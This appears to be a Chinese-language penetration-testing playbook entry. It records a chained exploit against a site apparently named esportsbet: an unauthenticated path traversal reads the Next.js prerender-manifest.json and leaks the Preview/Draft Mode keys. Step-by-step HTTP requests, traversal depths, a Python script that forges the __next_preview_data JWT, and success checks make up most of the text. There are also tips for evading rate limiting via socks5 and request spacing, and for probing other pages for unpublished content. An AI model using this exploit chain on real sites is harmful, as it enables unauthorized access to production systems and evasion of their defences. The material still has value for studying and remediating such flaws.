# Next.js prerender-manifest.json 泄露 Preview/Draft Mode 三密钥 → 伪造预览 Cookie 进入 Draft Mode（dev/staging/生产均实测）
# category: auth-bypass | severity: medium | verified: 2026-11-04 task#27（finding_id=139 dev/staging；finding_id=141 生产，并修正旧「生产证否」记录）

## 关联条目（职责划分，勿重复手搓）
- esportsbet-translations-path-traversal（id 591）/ esportsbet-translations-path-traversal-dev-staging（id 611）：
  本条的入口基元 —— /api/internal/translations GET file 参数零鉴权路径穿越（仅放行 .json 后缀）。
- esportsbet-translations-write-gated-negative（id 594）：同接口写路线证否
  （PUT/DELETE 被 NODE_ENV 门禁；%00/%2500/双写后缀绕过均无效）。
- 本条记录链式成果：穿越 → 读 .next/prerender-manifest.json → 伪造 Preview Cookie → 生产 Draft Mode。

## 原理
Next.js（pages router，Preview/Draft Mode）构建产物 .next/prerender-manifest.json 的
preview 段明文存放三个值：
  previewModeId            —— __prerender_bypass Cookie 的合法值（单凭它即可进 Draft Mode）
  previewModeSigningKey    —— __next_preview_data JWT 的 HS256 签名密钥
  previewModeEncryptionKey —— AES-256-GCM 密文的 PBKDF2-SHA512 派生口令
任何能读到该 .json 的原语（路径穿越/备份泄露/目录列举）都等于把预览态万能钥匙交出。
注意：dev/staging/生产各环境密钥互不相同（实测 dev=003200d3…<REDACTED>、
staging=6621047e…<REDACTED>、生产=ec437ba4…<REDACTED>，均为 32hex，原值不入库、
留存任务目录），用哪台的密钥就打哪台。

## 前置条件
1. 入口：GET /api/internal/translations/?lang=<lang>&file=<path> 零鉴权（生产 CloudFront 前置
   也不拦，实测 x-cache: Miss，该响应不回源缓存）；file 仅放行 .json 后缀
   （prerender-manifest.json 天然满足）；../ 层数按部署深度 2~8 调整（本目标 4 层到构建根）。
2. 网络：dev/staging 走 socks5 出口（curl 加 --socks5-hostname，让代理侧解析 DNS），
   每请求间隔 ≥4s；生产直连，间隔 ≥5s（防风控/断连）。
3. 伪造脚本依赖：python cryptography（实测 47）。

## 第 1 步：读清单拿三件套
GET /api/internal/translations/?lang=en-us&file=../../../../.next/prerender-manifest.json HTTP/1.1
Host: <TARGET>

→ 判据：200 application/json（约 80KB；实测生产 80199B），preview 段含
"previewModeId":"<32hex>","previewModeSigningKey":"<64hex>","previewModeEncryptionKey":"<64hex>"

## 第 2 步：仅凭 previewModeId 进 Draft Mode（零成本，先做；dev/staging/生产均实测成立）
GET /wallet/ HTTP/1.1
Host: <TARGET>
Cookie: __prerender_bypass=<previewModeId>

成立判据（生产 /wallet/ 实测：200/290333B，基线 290462B）：
- 无 Set-Cookie 清除动作（基线/错误值请求会被清 Cookie）；
- Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate；
- HTML __NEXT_DATA__ 出现 "__N_PREVIEW":true 与 "isPreview":true；
- x-cache: Miss from cloudfront（证明是源站真实渲染，非 CDN 缓存回放）。

对照实验（必做，排除「任意 Cookie 都生效」的误报）：换成同长度错误值
Cookie: __prerender_bypass=deadbeefdeadbeefdeadbeefdeadbeef
→ 预期 Set-Cookie: __prerender_bypass=; Expires=Thu, 01 Jan 1970…（__next_preview_data 一并被清），
响应回落基线大小、无 isPreview（生产实测 290462B）。
这组对照证明服务端确实逐值比对 previewModeId，是真命中而非行为巧合/缓存。

## 第 3 步：伪造完整 __next_preview_data（可选加强，证明密钥真正可用）
按 Next.js setPreviewData 官方实现（与实测算法一致）：
  data = hex( salt(64B) ‖ iv(16B) ‖ tag(16B) ‖ AES-256-GCM(key, iv, plaintext) )
  key  = PBKDF2-HMAC-SHA512(password=previewModeEncryptionKey, salt, 100000 轮, 32B)
  JWT  = {"alg":"HS256","typ":"JWT"} 头，payload={"data":data}（SignJWT 默认附 iat、exp=1d），
         HS256 密钥 = previewModeSigningKey
（两个密钥 Next.js 均按原样字符串使用，不做 hex 解码；实测与上游源码一致）

```python
import os, json, hmac, hashlib, base64
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

def _b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge_preview_data(plaintext: bytes, signing_key: str, encryption_key: str) -> str:
    salt, iv = os.urandom(64), os.urandom(16)
    key = hashlib.pbkdf2_hmac("sha512", encryption_key.encode(), salt, 100000, 32)
    ct = AESGCM(key).encrypt(iv, plaintext, None)   # ct 末 16B 即 GCM tag
    header  = _b64u(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    payload = _b64u(json.dumps({"data": (salt + iv + ct).hex()}).encode())
    sig = _b64u(hmac.new(signing_key.encode(), f"{header}.{payload}".encode(), hashlib.sha256).digest())
    return f"{header}.{payload}.{sig}"

# Cookie: __prerender_bypass=<previewModeId>; __next_preview_data=<forge_preview_data(...)>
# plaintext 用站点预期的预览数据 JSON（本次实测可接受；具体格式未穷举）
```

判据：isPreview:true 且无清 Cookie。
错误形态定位表（实测）：
- 错误签名 / 错误 id            → Set-Cookie 清除（同第 2 步对照）
- 签名正确但密文损坏            → 404 空响应（解密失败路径）
- 若不生效先核对 PBKDF2 轮数、salt‖iv‖tag 顺序、密钥是否拿错环境

## 生产环境结论（2026-11-04 修正，覆盖本条旧「生产证否」记录）
- 旧记录（finding_id=139 时期，另见 finding #3584 的「prod 同值一律被清 Cookie」）：
  生产可读同组密钥但伪造 Cookie 4/4 被 Set-Cookie 清除 → 误判「生产证否」。
- 修正（finding_id=141，finding_checks.verdict=verified）：生产 /wallet/ 带生产自身 manifest 的
  previewModeId → 200/290333B（基线 290462B）、cache-control private,no-cache,no-store、
  无 Set-Cookie、"isPreview":true 与 "__N_PREVIEW":true，即生产 Draft Mode 可无凭据进入。
- 构建一致性三连（证明可读清单即运行构建，不存在第二份清单）：
  1) 首页 __NEXT_DATA__.buildId=<buildId>，与 file=../../../../.next/build-manifest.json
     （200/36288B）一致；
  2) GET /_next/static/<buildId>/_buildManifest.js → 200；
  3) distDir 对应 ../../dist/apps/<app>/.next/prerender-manifest.json 在 3~6 层穿越深度均
     404 {"error":"File not found"} → 排除「另一份构建持有不同密钥」假设。
- 前次 4/4 被清的原因未定论（疑跨环境密钥串用/测试时序）：教训是每次都用【当前目标本环境】
  manifest 的当前值重测，并复刻正负对照链（错误 id / 本环境 id / 无 Cookie 基线）自证，
  不要引用历史或跨环境 id 就下负面结论。
- 影响边界（生产 /wallet/ 实测）：Draft 态 pageProps 与基线一致，未额外泄露数据；影响为
  未授权切换生产请求渲染状态（isPreview:true、缓存策略变 private/no-store）。换其他页面
  逐个试 getStaticProps/getServerSideProps 的 preview 分支，可能读到未发布内容。

## 失败时常见原因
- 404 {"error":"File not found"}：../ 层数不对（2~8 层逐级试）或目标无 .next 目录；
  file 仅认 .json 后缀，无后缀文件（如 BUILD_ID）读不到。
- dev/staging 必须 --socks5-hostname 走 socks5（本机 fake-ip 会污染 DNS 解析）。
- 请求过密触发风控/断连：dev/staging ≥4s、生产 ≥5s 间隔。
- 密钥跨环境串用：三环境密钥互不相同，读哪台就用哪台的——目标「一律清 Cookie」多半是
  拿错了环境的 id，先跑对照链再下结论。